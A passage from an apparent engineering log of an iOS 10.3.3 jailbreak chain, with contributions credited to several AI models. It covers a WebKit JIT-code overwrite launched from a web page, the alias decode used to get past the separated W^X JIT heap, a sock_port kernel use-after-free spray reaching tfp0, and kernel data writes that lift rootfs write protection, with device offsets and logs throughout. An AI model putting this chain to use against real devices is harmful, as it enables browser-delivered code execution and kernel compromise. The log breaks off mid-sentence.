     sphfs, socktest, map_test, remount_test, dump, syncdump, probe_path;
     genjs already tolerates missing symbols).

2. PERSISTENCE (GLM; hy4/Qwen defer to the measured probe)
   - The journal is structurally dead: end_transaction fails blockmapping
     through the journal file VNOPs before any I/O.
   - Decision: detach the journal for this boot - hfsmp+0x3BC = 0, clear
     MNT_JOURNALED (0x00800000) in mnt_flag - then commit unjournaled:
     hfs_flushvolumeheader(hfsmp,1) and hfs_flush(hfsmp,5).  Source confirms
     every journal call in the VH path is `if (hfsmp->jnl)` with a
     VNOP_BWRITE else-branch, and hfs_start_transaction has a no-journal
     branch.  Downstream install unchanged.

3. SEQUENCING / TELEMETRY (Qwen)
   - Canary BEFORE the shim/probes; probes only on canary failure (the shim
     may panic on XN kernel heap and must not burn a landing first).
   - One marker file per phase under /var/mobile/Media/tessera-state/,
     mode 0666, fsync, written before and after each risky step; the data
     volume's journal is healthy, so these survive reboot and name the death
     phase on the next AFC read.
   - Rescue job installed before the boot links are armed; activation plist
     last; abort with reboot(0) (clean data-volume unmount), RB_NOSYNC only on
     the fully verified success path.
   - Asset audit before any landing: size <= 147456, slen == 960, run <
     textend, stamps == dylib mtime, staged-file hashes.

## 157. Old loader + new payload (merged build, ?n=32)

n=31 (old page + old payload) proved the landing machinery still works: syslog
showed the loader letters P2a62000 C2a62000 K2a62000 E2a696f8 - destination,
copy, rebase/mprotect, and the entry address (base + 0x76f8 = V0MAP.run).  So
the chain and loader are fine; the regenerated page (new loader blob/patch
layout) was the regression: with it every attempt stopped at START/GW and never
reached BUILT.

Merged build ?n=32: loader.S restored to the pre-merge (proven) version, new
payload (147456 image, journal detach, canary-first, tessera-state markers)
behind it, 24 pins.  Attempt reached TAR/PAYLOAD dyl=155648, START, GW, A0,
A1 ok, A1b ok, ADDRS, A2, A3 - further than the new page but still short of
A4/POOL/BUILT/HOT, so the entry was not reached on that attempt.

Landing remains the limiting factor.  When the groom completes, the expected
sequence is P/C/K/E (syslog) then "TESS phase entry: begin" and markers under
/var/mobile/Media/tessera-state.

## 158. JIT-code-overwrite landing replaces the fake-object call (default)

§133/§136/§157 leave the fake-JSFunction construct call as the last stage of
the landing, and it is the stage that crashes (SIGSEGV at 0xc in JSC) or
silently never runs.  The run page now tries a new landing first: overwrite a
warmed JS function's JIT code with the loader blob and call the function
normally.  The old chain is kept for A/B and as the fallback.

### Sequence (run_go.html, `landJIT`)

1. `fx` (a 480-op integer dependency chain, so its DFG/baseline body is
   1.5-4 KB - the 960-byte blob must fit inside fx's own code region and not
   spill onto neighbouring JIT allocations) is warmed with 1200 calls.  That
   clears the DFG tier-up threshold; the background compile installs while
   the groom/relocation below run, so fx is usually DFG (tier 4) by the time
   of the walk.  Baseline (tier 3) works too and is only warmer.
2. addrof(fx) without a second groom: `big`'s butterfly IS the freed 1 MB
   block that `victim` still views, and the scan already established that
   `big[j]`'s payload word lives at `victim[s.found + 2j]` (that is how obj0/
   obj1 were read).  So `big[60001]=fx; addr=victim[s.found+120002]`.  The
   slot is cleared afterwards; fx is a real cell so a GC in between is safe.
3. Walk fx -> executable -> JITCode -> code start, with every pointer
   validated before it is dereferenced (heap range, raw Structure* at +0,
   vtable in shared-cache range, refcount 1..64, JITType 3..5, code odd and
   inside [poolStart, poolStart+16M)).  The walk tries JSFunction+0x14 first
   (device-proven: exec22.html/report 98 executed shellcode at the address
   this walk yields) and JSFunction+0x10 second (safari-603-branch tip
   layout) - see offsets below.
4. Identification: read 128 bytes at the code start and require fx's magic
   (0x73737373, embedded as fx's first op, materialised by the DFG/baseline
   as movw/movt imm16=0x7373 twice, or as a literal word).  If the magic is
   missing the walk landed on some other function: `JITREASON no-magic`,
   nothing is written, fall back.
5. Find the writable alias of the JIT pool by decoding jitWriteFunction
   (report 97: `movw/movt + add pc; ldr r1,[r1]; add r0,r1; ... b memcpy`),
   i.e. dst = rd32(G) + pool-relative offset; the device-proven ROP passes
   exactly such offsets (reports 98/157).  G is decoded from the movw/movt
   pair + ADR, must sit within 1 MB of the jwf slot, and the value read from
   it must be page-aligned and in user range (`bad-global`/`bad-mirror`
   otherwise).  Before any write, the alias must show the same bytes as the
   executable view for 3 words (`alias-mismatch` otherwise).  All reads;
   nothing faults if the decode is wrong.
6. Write through a fake TypedArray built by `G.buildFakeTA` over
   mirror+off: word 0 = 0x4778 (Thumb `bx pc`, 2 bytes) so the Thumb entry
   JSC uses switches to ARM at byte 4, then the same patched 240 words the
   old chain copies (`scw`, sentinels patched by mkpage.py: mmap/mprotect/
   sysc/syslog, src=len/flags=V0MAP.run entry, payload/plen, rebase table,
   malloc/textend/datasize/imgflags 0x1002, dest=poolStart).  fx's body is
   long enough that the 964 bytes stay inside fx's own region.
7. Verify by reading back through the EXECUTABLE view (the pool side) -
   word 1 must read 0xe3a00000 (`mov r0,#0`, the loader's first ARM
   instruction).  This is the check that proves the bytes the CPU will fetch
   are the blob (`verify-failed` otherwise, no call).
8. Cache hygiene without a flush call: 20000 stores over 256 KB of a pinned
   1 MB array stream L1-D towards L2.  JSC's own flush is
   sys_cache_control(2, code, size) (report 102), which a page cannot call;
   the device has repeatedly executed freshly written JIT code through these
   paths anyway (PWNED-EXEC ran with the ineffective sys_icache_invalidate in
   the chain, report 101; the 960-byte loader ran via the ROP copy, report
   157).  fx is never called between the tier-up and the overwrite, so the
   overwritten DFG body has most likely never been fetched either.
9. `fx()` is called normally with no arguments.  The loader reads its own
   patched literals (L_payload/L_plen/L_entry/L_len), does the rest, and
   never returns (`b 7b`), so control does not come back to the page.  If it
   DOES return, stale code ran: `J6 CALL-RETURNED`, fall back to the chain.

### Offsets used (arm32, iOS 10.3.3 WebContent, JSC 603.x) and sources

- JSFunction + 0x14 = m_executable (device-proven walk, exec22.html/report
  98; the shipped build's layout is m_scope@0xC, m_intrinsic@0x10,
  m_executable@0x14, i.e. it predates the intrinsic-to-ExecutableBase move
  that the safari-603-branch tip carries).  Fallback JSFunction + 0x10 =
  m_executable for the 603-tip layout (JSCallee::m_scope@0xC,
  m_executable@0x10, m_rareData@0x14; safari-603-branch JSFunction.h).  Both
  candidates are validated; 0x14 wins on this device.
- executable + 0x14 = m_jitCodeForCall: ExecutableBase is JSCell(8) +
  m_numParametersForCall@8 + m_numParametersForConstruct@0xC +
  m_intrinsic@0x10, then m_jitCodeForCall@0x14 (safari-603-branch
  ExecutableBase.h - the JITCode refs moved into ExecutableBase, so the
  offset holds for FunctionExecutable too).
- JITCode + 0x0C = m_ref.m_codePtr: JITCode is ThreadSafeRefCounted with
  virtuals (vptr@0, m_refCount@4, m_jitType@8), and JITCodeWithCodeRef's
  MacroAssemblerCodeRef starts at 0x0C with the code pointer first
  (safari-603-branch JITCode.h).  Thumb bit set, as measured (report 97.1:
  "code 0x44b90201 (Thumb)").
- poolStart = rd32(0x3864d548+slide) and jwf = rd32(0x3864d550+slide):
  unchanged from the device-proven chain (reports 97-98, 157); slide from
  the UClass destroy pointer as before (A3).

### Marks a landing run should print

    START GW FW A0 A1 ok try=1 A1b ok t=.. A2 hdr ADDRS .. A3 .. RELOC ..
    A4 .. POOL ..
    J1 fx=<fn addr>
    J2 exec=<executable> jit=<jitCode> code=<code start, thumb> tier=3|4
       execOff=0x14|0x10
    J4 magic ok
    JWF <first 48 bytes of jitWriteFunction>
    J3 global=<G> mirror=<writable alias> off=<code-poolStart> dst=<mirror+off>
    J3V alias=3/3
    J4V verify ok w0=e3a00000 want=e3a00000
    J5 CALL fx()
    (silence - the loader is running; syslog then shows P/C/K/E and the
     payload's own TESS lines, markers under /var/mobile/Media/tessera-state)

A stale execution instead prints `J6 CALL-RETURNED stale code ran` followed
by `JITFB falling back to chain` and the old path's SCW/CHAIN/BUILT/HOT
marks.  Every other failure prints `JITREASON <why>`: no-fx-addr,
walk-failed, no-magic, jwfunreadable, no-movw-movt, no-adr, bad-global <g>,
bad-mirror <m>, alias-mismatch, nofake, verify-failed - and then falls back
to the chain (except ?land=jitonly, which stops at GIVEUP for clean A/B).

### What could still go wrong on device

- The write path (steps 5-7) is read-validated before every store, so a
  wrong mirror decode costs a fallback, not a fault - but it has not run on
  hardware yet.  If jitWriteFunction's shape differs from report 97's
  description, the JWF hex in the log is the ground truth to re-derive it.
- The flush is the one step with no device proof for 960 bytes without
  sys_cache_control.  If the CPU executes stale bytes at fx's entry the call
  returns (J6) and the chain lands; if it executes a MIX, WebContent dies
  (SIGILL) and the attempt is spent - the retry policy treats it like any
  other dead load.
- The DFG tier-up is expected but not required; if the build tiers up
  synchronously (useConcurrentJIT off), the DFG body has executed once and
  is warm - the write still proceeds (tier is logged) on the strength of the
  measured fresh-fetch behaviour.
- `new Function`-style body growth: fx's body is deliberately static and
  oversized so no DFG shrinkage puts the 964-byte write outside fx's region.
  If a future build shrinks DFG output below 960 bytes the write would
  overrun into the next pool allocation - watch `off` and the pool values in
  J2/J3 when the JSC build changes.

## 159. JIT pool is R-X on iOS 10; write thunk is the alias source

GLM's sourced result (Safari-603.3.8): Bulletproof JIT shipped with iOS 10, not
11. Options.cpp sets useSeparatedWXHeap for PLATFORM(IOS) with no ARM64 gate;
ExecutableAllocatorFixedVMPool creates the exec pool R-X via mprotect and a
separate RW alias via mach_vm_remap; all JIT writes go through jitWriteFunction
(performJITMemcpy). Direct writes at the code address would SIGSEGV, so the
?direct=1 idea was invalid.

On armv7 the thunk is genericWriteToJITRegion, which takes the alias base from
the static global startOfFixedWritableMemoryPool, loaded through a PC-relative
literal - not a movw/movt immediate. That is why findMirror failed.

Device data (n=42): jwf = 0x20102ac3; 32 bytes at jwf&~1:

    46f68a11 c1f60711 79440968 08441146
    1a4698f2 f6bcb0b5 02af0446 a0690025

No ldr.w rX,[pc,#imm] (0xF8DF) and no movw/movt pattern in those bytes, so the
value the page calls "jwf" is not the thunk entry on this build (it may be the
address of the jitWriteFunction variable, or a stub). Next step is offline: decode
these bytes (or read the pointer stored at jwf first) and locate
startOfFixedWritableMemoryPool, then write the loader at alias + (code - pool).

## 160. The writable-alias decode, proved against the 10.3.3 armv7s cache

The JIT landing failed at findMirror because the value at JSC::jitWriteFunction
is not a runtime-generated thunk: on armv7 jitWriteThunkGenerator returns
createSelfManagedCodeRef(&genericWriteToJITRegion - 1), so jitWriteFunction is
a cached Thumb pointer that tracks the dyld slide. Device: 0x20776ac3 at
slide 0x1d84000 -> static 0x1e9f2ac3 (0x1e9f2ac2 for the code).

Safari-603.3.8 sources confirm the shape:

    static uintptr_t startOfFixedWritableMemoryPool;
    static void genericWriteToJITRegion(off_t offset, const void* data, size_t n)
    { memcpy((void*)(startOfFixedWritableMemoryPool + offset), data, n); }

and initializeSeparatedWXHeaps sets startOfFixedWritableMemoryPool to the
mach_vm_remap of jitBase (pool base + one page), mprotects jitBase R-X and the
alias RW, and startOfFixedExecutableMemoryPool = jitBase.

32 bytes at 0x1e9f2ac2 (read on device, also found at cache file 0x49f2ac2,
mapping 1 = RX, VA 0x1a000000 + offset):

    46f68a11 c1f60711 79440968 08441146 1a4698f2 f6bcb0b5

    movw r1, #0x698a ; movt r1, #0x1907 ; add r1, pc ; ldr r1,[r1]
    add r0, r1 ; mov r1,r2 ; mov r2,r3 ; b.w memcpy

so G = pc(add) + imm = 0x1e9f2ace + 0x1907698a = 0x37a69458. G lies in cache
mapping 2 (RW, VA 0x34cb4000..0x3872c000) and is zero-filled __bss in the file
(file offset 0x1da69458). The runtime value at G is the alias base; the write
target for pool offset off is alias + off, with no bias.

Call entry: MacroAssemblerCodeRef stores m_codePtr first, so JITCode+0x0C is
m_ref.m_codePtr (the call entry, Thumb-decorated) and DirectJITCode+0x14 is
m_withArityCheck (JITCode::execute uses addressForCall(MustCheckArity) when the
proto frame needs it). The page now plants the blob at both entries when they
differ, and calls fx(1,2,3) with exact arity.

Page changes (run_go.html / run.html, served as ?n=44):
- aliasCandidates(): decodes movw/movt+add pc from jitWriteFunction, adds
  g, g-4, g+4, and the offline slot 0x37a69458+slide; landJIT accepts only a
  candidate whose alias view matches the executable view for 3 words.
- removes the invalid direct-write path (the pool is R-X on iOS 10).
- plants at code and at the arity entry; verifies through the exec view.
- cache hygiene: 1 MB L1-D stream (writeback), then 600/1400 distinct
  new Function JIT bodies executed to evict L1-I; three attempts, each with
  a bigger eviction, before falling back to the chain.

Marks: JWF/JWG (stub bytes and decoded slot), J3 g/alias/dst/match=N/3,
J3V, J3A (arity), J4V ok w0=e3a00000, J5 CALL fx() att=N ic=..., then the
loader and TESS phase entry. A J6 means the write verified but the fetched
code was stale or the target was not fx (fallback follows).

## 161. Alias decode independently verified; landing hardened

GLM (Safari-603.3.8 sources) confirmed every leg of the alias derivation:

- startOfFixedWritableMemoryPool is assigned exactly once, to the
  mach_vm_remap(VM_FLAGS_ANYWHERE) of jitBase, and the alias covers the JIT
  region 1:1; destination = alias + (dst - startOfFixedExecutableMemoryPool),
  no bias or masking.  jitWriteFunction is published after that assignment, so
  a non-null value implies the alias exists.
- ADD (register) T2 reads PC as instr_addr+4 with no Align(4); G =
  0x1e9f2ace + 0x1907698a = 0x37a69458.  (The Align(4) variant would not be
  word-aligned, which also rules it out.)
- genericWriteToJITRegion/performJITMemcpy do no cache maintenance; JSC flushes
  later in LinkBuffer::performFinalization via
  sys_cache_control(kCacheFunctionPrepareForExecution).  So a write made from
  JS must force coherence itself: dirty L1-D -> L2 is load-bearing, and L1-I
  eviction is required because a tier-4 body has already been fetched.
- Calls with argc >= declared params enter JITCode+0xC (m_ref.m_codePtr)
  directly; short/varargs calls enter the DFG arity stub, which branches to the
  body.  ExecutableBase+0x1C is the cached arity entrypoint; DirectJITCode+0x14
  is m_withArityCheck.  The page plants at both JITCode entries.

GLM's JSFunction layout (m_executable@0xC) comes from the 603 tag, not the
shipped 10.3.3 build.  Report 98 proved +0x14 on this device by executing
PWNED-EXEC from the code address that walk returned, so +0x14 stays.

Page hardening (served as ?n=45):
- reject a code address that is not word-aligned (ARM-state entry requires it);
- magic scan widened to 512 bytes (same page as the 940-byte write);
- verify the ENTIRE blob (all 235 words) and the 0x4778 halfword through the
  executable view, not just 3 words;
- the loader spins at label 7 after the entry returns, so fx() cannot return
  once the loader starts: J6 unambiguously means the stale body ran, and the
  retry loop cannot double-install.

## 162. Why the sock_port spray never landed: the pipe buffer is 64 KB

Device run (n=45, semi build, JIT landing proven): the payload ran, sock_port
started, and after 74 seconds it logged

    [*] second pipe buffer: 0xcce0a000
    [-] spraying failed!
    TESS ABORT phase=root-tfp0 code=-1 errno=1 (reboot 0)

with no free_via_uaf error, i.e. the 10000-iteration reclaim loop ran to
exhaustion and the WebContent process was still alive (the watchdog theory is
wrong for this run). The panic ~100 s later gives the cause:

    panic(cpu 1 caller 0x8b68e233):
      "vm_map_delete(0xcbae3660,0x80310000,0x80320000): no map entry at 0x80310000"
    Kernel slide: 0x0b600000   Kernel text base: 0x8b601000
    Panicked task: pid 214: com.apple.WebKit

0x80310000 is the first pipe's buffer pointer and the deleted range is 0x10000,
so the pipe buffer is a BIG_PIPE_SIZE (64 KB) allocation. xnu-3789 pipe.h has
struct pipe starting with struct pipebuf {cnt,in,out,size,buffer}, buffer at
+0x10, so the offset was right and the address was the real buffer.

The armv7 path wrote 0x8000 into the pipe, but XNU still allocated 0x10000.
The spray allocated pipebuf_size/sizeof(uintptr_t) = 0x2000 OOL port pointers =
0x8000 bytes, so it could never reclaim the 0x10000 block. The panic is the
deferred double free: free_via_uaf removed the 64 KB mapping, then process exit
ran pipe_free -> kmem_free on the same range.

Fix (outprod30): pipebuf_size = 0x10000 on both arches (spray = 0x4000 ports =
0x10000 bytes), the setup buffer is malloc'ed instead of static BSS (image
shrinks 0x24000 -> 0x1c000), and the pipe setup write/read returns plus the
pipebuf size/cnt/in/out fields are logged.

## 163. The spray's real blocker: 16383 rights per mach message

Instrumented run (n=49) finally separated the failure from the free:

    pipe setup size=0x10000 write=65536 read=65536 prime=4
    pipe buffer: 0xd2306000
    pipe size=0x10000 cnt=0x4 in=0x4 out=0x0
    second pipe buffer: 0xc479f000
    target port 0x480b  target addr 0xc48bfbc8
    free_via_uaf ret=0
    spray 0 p=0x0 rr=-1 got=0x0 want=0xc48bfbc8   (2000 iterations)
    [-] failed to send message: (ipc/send) msg too large

The pipe and the free were correct all along; fill_kalloc_with_port_pointer's
mach_msg was rejected. xnu-3789.70.16 ipc_kmsg.c:

    /* Sending more than 16383 rights in one message seems crazy */
    if (total_ool_port_count >= (MACH_PORT_UREFS_MAX / 4))
            return MACH_SEND_TOO_LARGE;

MACH_PORT_UREFS_MAX is 65535, 65535/4 = 16383, so the count must be <= 16382.
The armv7 spray asked for pipebuf_size/sizeof(uintptr_t) = 0x10000/4 = 0x4000
= 16384: over by two. arm64 uses 0x2000 and never hits it.

The kdata is `data = kalloc(ports_length)` with
ports_length = count * sizeof(mach_port_t) = count * 4 on 32-bit. count=16382
gives 65528 bytes; kalloc_max = 0x4000 and kalloc_max_prerounded = 0x2001, so
this is kalloc_large -> kalloc_map -> kernel_memory_allocate, which computes
map_size = vm_map_round_page(size) = 0x10000. That is exactly the freed pipe
buffer's kalloc_map entry, so first-fit reuses it and the pipe read returns the
first port pointer.

choose_pipespace trap (GLM/Daybreak, source-verified): the loop returns the
block strictly above target, so a 0x4000 write still allocates 0x10000. A real
16 KB pipe would need a write in 0x2001..0x3FFF. The verified 0x10000 pipe is
the right one; do not shrink it.

Fix (outprod34): pipebuf_size stays 0x10000; the spray count is capped at
16382 (spray_count_max), logging p/rr/got/want during the loop. The post-tfp0
cleanup zeroes the whole first pipebuf and verifies it, because the receive
path frees the OOL kdata a second time (ipc_kmsg_copyout_ool_ports_descriptor
does kfree(dsc->address, ports_length)); without that, pipe_free double-frees
the 16-page hole and panics exactly like report 162.

Layout check (clang armv7 record layout): kport_t places ip_receiver at 0x44
and ip_kobject at 0x48, the device-validated real-port offsets; ip_messages
(kport_t +0x10..0x44) mirrors struct ipc_mqueue, and ktask_t's map is at 0x14.

## 164. Journal-detached rootfs writes corrupt the HFS catalog

The semi build reached the whole chain (landing, tfp0, root creds, rw mount,
journal detach, canary, procyon-data) and then corrupted the root volume.
On the next rw mount the kernel panicked in hfs_swap_HFSPlusBTInternalNode:

    panic: "hfs_swap_HFSPlusBTInternalNode: catalog key #12287 offset too big (0x0A52)"
    Panicked task: pid 197: com.apple.WebKit

This is not an exploit bug. HFS on this volume is journaled; report 156
could not make journal transactions commit (finish_end_transaction failed
blockmapping through the journal-file VNOPs), so the payload detached the
journal (hfsmp->jnl = 0, MNT_JOURNALED cleared) and wrote "unjournaled".
HFS metadata updates are not atomic without the journal: the canary file
(/usr/.tessera-canary) and the mount update flushed catalog metadata out of
order and left the B-tree inconsistent. Device was restored to clean 10.3.3
afterwards; the seven payload files were re-staged in /var/mobile/Media.

Two safe write paths, both avoiding unjournaled rootfs metadata:

(A) Repair the journal (preferred; keeps the real install).
    Investigate why the first transaction write fails: hfsmp->jnl flags/
    aborted/header_buf/cur_tr, the journal vnode's v_data and blockmap, and
    whether the journal is JOURNAL_INVALID from an earlier failed commit.
    If commits can be made to work on a clean boot, drop the detach and let
    tf_commit commit; every rootfs change is then atomic and the existing
    dpkg/procyon path is safe as designed.

(B) /var-only install (safe fallback, weaker product).
    Never touch the root volume's metadata: dpkg --instdir/--admindir into a
    tree on /var (journaled), chroot into it for apt-get/dpkg, run Breakfast
    from that tree. No rootfs writes means no corruption, but Breakfast is
    not a SpringBoard app and the result is a chroot environment rather than
    a system jailbreak.

Recommendation: (A). Next session starts with a journal probe on the clean
volume (write one file to /, fsync, sync, then read hfsmp->jnl flags and the
journal vnode state) before any install work, so the failure is measured
instead of assumed.

## 165. HFS journal: the blockmap failure is on metadata file vnodes

GLM's source-verified answer (hfs-366.70.1 is published at
apple-oss-distributions/hfs). The journal transaction write does not map
.journal: jnl->jdev is hfsmp->jvp (the .journal file vnode) and jnl->fsdev is
hfs_devvp, but finish_end_transaction() blockmaps every *metadata file* buffer
through its own vnode (catalog, allocation, extents, attributes) with direct
hfs_vnop_blktooff/hfs_vnop_blockmap calls. blktooff fails only on vp == NULL;
blockmap fails in MapFileBlockC/SearchExtentFile (offset past ff_blocks, or an
overflow-extent B-tree read failing while the transaction holds locks - the
rootfs catalog has more than 8 extents).

Device-side offsets confirmed by the struct layout: hfsmount devvp 0x34,
extents_vp 0x38, catalog_vp 0x3c, allocation_vp 0x40, attribute_vp 0x44,
jnl 0x3bc, jvp 0x3c0. The journal struct's pointer offsets are disputed
(jdev 0x18 vs 0x20); the probe reads both and lets the device decide.

Failure semantics: bad_journal -> abort_transaction marks the modified
metadata buffers clean and releases them without writing, sets
JOURNAL_INVALID, and later transactions fail into the unjournaled path. The
failed transaction itself is safe. The volume is bricked at the *next boot*
when a stale on-disk journal header causes old transactions to be replayed
over metadata that was written unjournaled. That is exactly what happened in
report 164: the semi build detached (hfsmp->jnl = 0, MNT_JOURNALED cleared)
while the on-disk jhdr was stale, then wrote, then rebooted.

Rules from this:
- never clear JOURNAL_INVALID/flush_aborted/flushing/writing_header/
  cur_tr/active_tr/owner/nested_count by hand;
- if a transaction fails, stop writing and reboot; the abort path is safe;
- if the detach path is ever used, first FLATTEN the on-disk journal header
  (start == end at jhdr+0x08/+0x10, recompute the checksum at +0x24) via
  buf_meta_bread(hfs_devvp, jdev_offset/512, 512) + buf_dataptr + buf_bdwrite,
  so the next boot's replay is a no-op.

Probe order (device, clean volume):
1. n=58: read-only dump of journal state, both jdev/fsdev layouts, and the
   system vnodes. No writes.
2. Next: kx_init + shim_init, then buf_meta_bread (VA 0x800ed65e) on catalog,
   allocation, extents and the device vnode at blk 0 / 0x1000. Zero-risk
   preflight of the exact mapping the commit needs.
3. Only if every bread passes: canary write + journaled commit (journal_flush
   + hfs_flushvolumeheader + hfs_flush). If any bread fails, log and reboot
   with no writes; the volume stays clean.

## 166. The journal commit failure is the IOMedia write-protect, and it is a field

GLM's source resolution, confirmed against the device logs and the sources
here. The `strategy err 0xd` is `kIOReturnLockedWrite`. The string
"device is write locked" is not a check site: it is the IOService error-name
table entry (`xnu-3789.70.16 iokit/Kernel/IOService.cpp:5682`,
`{kIOReturnLockedWrite, "device is write locked"}`), printed by whoever
received the error. That is `IOMediaBSDClient`'s strategy path:

    IOMediaBSDClient.cpp:3136  IOLog("%s: %s.\n", minor->name,
                                     minor->media->stringFromReturn(status));

so the message "disk0s1s1: device is write locked." is the media object
refusing the write, not the VFS and not the journal code.

The only gate on iOS is the media's `_isWritable`:

    IOStorageFamily-238.0.1 IOMedia.cpp:799-807
      if (_openLevel == kIOStorageAccessReader) { ... }   // falls through on iOS
      if (_isWritable == 0) complete(completion, kIOReturnLockedWrite);

`_isWritable` is set once in `IOMedia::init` from
`IOBlockStorageDriver::recordMediaParameters` ->
`getProvider()->reportWriteProtection()` (the closed AppleS5L8950XDIO-family
NAND driver). Consequences:

- It cannot be cleared by reopening the device: era-238 `IOMedia::handleOpen`
  rejects a writer open when `_isWritable` is false, and mount_common's
  update path tolerates the failed `d_open(FWRITE)`, which is exactly why the
  rw remount "succeeded" (`mf 0x0480d008`) while every commit failed.
- A code patch now is useless: patching reportWriteProtection only affects
  media created later, i.e. at boot. This is why procyon's stage3 table has
  no IOStorage/NAND patch: procyon's `mapForIO` patch is APFS
  `LightweightVolumeManager::_mapForIO` (kernel string `_mapForIO` /
  "LightweightVolumeManager::_mapForIO", static 0x80cca184), not this lock.
  Procyon only ever sees the media stack after a boot in which its other
  patches were already in place.
- Not screen-lock, passcode or entitlement related: the probe ran with
  SpringBoard authenticated and the display unlocked, and the lock messages
  start with the first rootfs write attempt of the boot (8,942 lines from
  01:29:48), while /var writes (disk0s1s2) work normally.

The field is reachable post-boot with tfp0: enumerate `IOMedia` through
IOKit, match `BSD Name`, take the kernel object from the service port
(`ip_kobject`), and write 1 to `_isWritable`. armv7 IOMedia ivar layout
(IOMedia.h 238.0.1, clang record layout: 64-bit fields are 4-aligned here):

    B+0 expansionData, B+4 _attributes, B+8 _isWhole, B+9 _isWritable,
    B+12 _mediaBase, B+20 _mediaSize, B+28 _openLevel, B+32 _reserved0320,
    B+36 _preferredBlockSize        =>  _isWritable = _mediaSize_off - 11

The locator anchors on the object's own `_mediaSize` equal to the IOKit
"Size" property plus `_mediaBase == 0`, and only writes when the signature is
unique and the current byte equals the object's "Writable" property. This is
reversible and dies at reboot.

Build n=61 does this before the canary: read-only dump of both media objects
(disk0s1s1 and the writable disk0s1s2 as the control), the field write, then
the same one-file journaled write + fsync + sync as n=60. Success criterion
is a journal state after sync with flags still 0x200000 (USE_UNMAP only),
abort 0, and an advanced sequence number; failure is the same
JOURNAL_INVALID/abort as n=60 and the usual stop-and-reboot rule.

## 167. Kernel __PRELINK_TEXT is read-only: the LwVM patch must be a data write

n=62 applied procyon's P_MAPFORIO (0x80cca184) patch through tfp0
`mach_vm_write` before the canary. It panicked immediately:

    panic: kernel abort type 4: fault_type=0x3, fault_addr=0xa12ca188
    Kernel slide 0x20600000, kernel text base 0xa0601000
    fault_addr - slide = 0x80cca188 = P_MAPFORIO + 4
    pc = 0xa0607ea8 (kernel copyout/copy path)

So the write faulted on the prelinked text page itself: `mach_vm_write`
through tfp0 cannot write kernel text (RO page), exactly the report-118
failure mode, now confirmed for a __PRELINK_TEXT address (not only base
kernel __TEXT). Any future text patch needs a real alias: `mach_vm_protect`
first (unproven here), a page-table AP-bit change, or a data-only fix.

The same run's state (n=61 data) also confirmed the mount upgrade's
mechanism: mount_common's SECURE_KERNEL test at 0x801030e2 is
`if (vp->v_flag & VROOT && vp->v_mount->mnt_flag & MNT_ROOTFS)` then
`if (!(flags & MNT_RDONLY)) EPERM`; procyon's mount_patch turns the
`beq` at 0x801030e2 into a branch that skips the EPERM path. Our
MNT_ROOTFS clear is equivalent for the update call.

Because a panic cuts the syslog stream, the n=62 `dev_open_state` /
live-media dumps were lost. n=63 therefore drops the text patch entirely:
it logs the live minor's media pointer/`_isWritable`/class, walks the
IOService parent chain of the live media (class, name, object, 0x100-byte
dump at every level), and probes any LwVM/Volume/Partition ancestor's
`+0x104` -> volume `+0x20` byte - the flag tested by the LwVM
`_mapForIO` site - before running the canary. The fix, if LwVM is in the
chain, is then a one-byte data write, not a text patch.

## 168. Exploit-free IOKit walk: LwVM is the rootfs volume layer

n=70 ran a userland-only build (WebKit landing, then the dylib entry does
IOKit registry work only; no tfp0, no sock_port, no kernel writes). It
enumerated all four IOMedia objects and walked the IOService parent chain
of each, dumping the full property dictionary at every level.

Rootfs leaf:

    IOMedia "System"  BSD Name=disk0s1s1  Writable=0  Open=1
      Size=0xa5459000  Base=0x6000  Preferred Block Size=0x1000
      Partition ID=1   UUID=256D1C15-...  Content=Apple_HFS GUID
      Leaf=1  Whole=0  Removable=0  Ejectable=0  BSD Major=1 Minor=2

Data leaf (control):

    IOMedia "Data"    BSD Name=disk0s1s2  Writable=1  Open=1
      Size=0x30bba7000 Base=0xa545f000  Partition ID=2

Full provider chain, identical for both leaves:

    IOMedia(System/Data)
      IOGUIDPartitionScheme   (IOPersonalityPublisher =
                               com.apple.driver.LightweightVolumeManager)
      LwVMMedia  BSD Name=disk0s1  Writable=1  Content Hint=
                 LightweightVolumeManager_Media  Open=1
      LightweightVolumeManager (IOUserClientClass=LwVMUserClient)
      IOMedia disk0  Writable=1  Whole=1  Open=1
      IOBlockStorageDriver
      IOFlashBlockDevice
      AppleSwissPPNFTL
      IOFlashStoragePartition / IOFlashStorageDevice /
      IOFlashPartitionScheme / AppleIOPFMI

So LwVM is definitively in the rootfs path for this HFS+ 32-bit device
(io_guid_partition_scheme is published by the LwVM kext).  The only
registry-layer policy difference between rootfs and /var is the leaf
IOMedia "Writable": 0 vs 1.  Both leaves are live: Open=1, BSD major/minor
present, Base/Size match the partition map.

This also settles the earlier contradiction: the IOMedia object dumped in
n=61 (0x804819c0, Writable property 0 but ivar byte 1, _expansionData NULL)
was a dead element.  The live media is the one the IOKit walk shows with
Open=1 and Writable=0; the jprobe dev_open_state (MinorSlot) will name it
and the next run flips its _isWritable if it reads 0.

Plan from here: flip the live System media's _isWritable (one validated
byte) and run the journal canary.  If the commit still fails, the
remaining gate is LwVM's per-volume read-only state consumed by the
_mapForIO check (obj+0x104 -> volume+0x20), which is the next byte to
clear - no kernel text patch is required for either.

## 169. mach_vm_protect cannot make kernel text writable

n=76 called, immediately after tfp0 and before any other work:

    mach_vm_protect(tfp0, slide + 0x80cca000, 0x1000, 0, 7)   -> 0x2
    mach_vm_protect(tfp0, slide + 0x80103000, 0x1000, 0, 7)   -> 0x2

0x2 is KERN_PROTECTION_FAILURE, so the kernel-map entries' max
protection does not include WRITE for either the prelinked kext text or the
base-kernel text. Combined with the report-167 fault (mach_vm_write to
0x80cca188 panics), text patching through tfp0 is definitively closed on
this kernel. Any fix must be a data write.

The same run also confirmed the live media's ivar: in the n=75 chain probe
the live System IOMedia (0x804a9b80) had _isWritable=1 and _openLevel=3, so
IOMedia::write passes; the refusal is inside LwVM's _mapForIO. The
[manager+0x104] object was the same for rootfs and /var (0x801ecba0,
+0x20 = 1), so that field is not the per-volume discriminator either.

## 170. ROOTFS WRITE UNLOCKED: journaled commit succeeds

n=85 is the first run whose journaled rootfs write actually committed. The
three runtime changes:

1. LwVM per-partition write lock: `manager = LightweightVolumeManager`
   (found via the IOService chain of `disk0s1s1`), partition count at
   `manager+0x100`, pointers at `manager+0x104 + i*4`.  partition[0] is the
   System volume (base `0x6000`), partition[1] the Data volume (base
   `0xa545f000`).  Clear **one byte** at `partition[System]+0x20`
   (`LwVMPartition::isWriteProtected`).  `_mapForIO` (0x80cca0dc) returns
   `0xe00002c4` kIOReturnLockedWrite from this byte.

2. The earlier index-0 gate: `PE_i_can_has_kernel_configuration()` is a
